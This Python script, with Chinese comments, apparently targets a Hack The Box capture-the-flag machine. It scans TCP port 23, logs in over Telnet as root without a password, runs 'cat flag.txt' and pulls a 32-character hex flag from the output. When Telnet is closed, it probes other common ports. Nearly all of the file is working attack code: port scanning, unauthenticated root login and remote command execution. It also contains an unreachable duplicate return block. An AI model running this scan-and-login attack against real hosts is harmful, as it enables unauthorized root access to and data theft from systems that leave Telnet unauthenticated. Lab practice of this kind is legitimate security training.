#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
超快速HTB Telnet扫描和攻击
直接扫描端口23并尝试攻击
"""

import socket
import sys
import telnetlib

def quick_scan_port23(host, timeout=3):
    """快速扫描端口23"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        result = sock.connect_ex((host, 23))
        sock.close()
        return result == 0
    except:
        return False


def quick_telnet_exploit(host, port=23):
    """快速Telnet利用"""
    try:
        print(f"[*] 连接 {host}:{port}")
        tn = telnetlib.Telnet(host, port, timeout=10)
        
        print("[*] 等待login提示...")
        tn.read_until(b"login: ", timeout=5)
        
        print("[*] 发送用户名: root")
        tn.write(b"root\n")
        
        print("[*] 等待shell...")
        tn.read_until(b"# ", timeout=5)
        print("[+] 登录成功!")
        
        print("[*] 执行: cat flag.txt")
        tn.write(b"cat flag.txt\n")
        
        import time
        time.sleep(0.5)
        
        tn.write(b"exit\n")
        output = tn.read_all().decode('utf-8', errors='ignore')
        
        # 提取flag - 查找32位十六进制字符串
        import re
        flag_pattern = r'\b([a-f0-9]{32})\b'
        matches = re.findall(flag_pattern, output, re.IGNORECASE)
        
        flag = matches[0] if matches else None
        
        return {
            'success': True,
            'flag': flag,
            'output': output
        }
        
        return {
            'success': True,
            'flag': None,
            'output': output
        }
        
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


def main():
    host = "10.129.98.105"
    
    if len(sys.argv) > 1:
        host = sys.argv[1]
    
    print("="*60)
    print("HTB Telnet 快速扫描和攻击")
    print("="*60)
    print(f"目标: {host}\n")
    
    # 1. 快速扫描端口23
    print("[1] 扫描端口23...")
    if quick_scan_port23(host):
        print("[+] 端口23开放!\n")
        
        # 2. 尝试攻击
        print("[2] 尝试Telnet攻击...")
        result = quick_telnet_exploit(host)
        
        if result['success']:
            print("\n" + "="*60)
            print("攻击成功!")
            print("="*60)
            if result['flag']:
                print(f"\n🚩 FLAG: {result['flag']}\n")
            print("完整输出:")
            print("-"*60)
            print(result['output'])
            print("="*60)
        else:
            print(f"\n[-] 攻击失败: {result['error']}")
    else:
        print("[-] 端口23未开放")
        print("\n尝试扫描其他常见端口...")
        
        common_ports = [21, 22, 80, 443, 3306, 3389, 8080]
        open_ports = []
        
        for port in common_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                if sock.connect_ex((host, port)) == 0:
                    open_ports.append(port)
                    print(f"  [+] 端口 {port} 开放")
                sock.close()
            except:
                pass
        
        if open_ports:
            print(f"\n发现开放端口: {open_ports}")
        else:
            print("\n未发现常见开放端口")


if __name__ == "__main__":
    main()
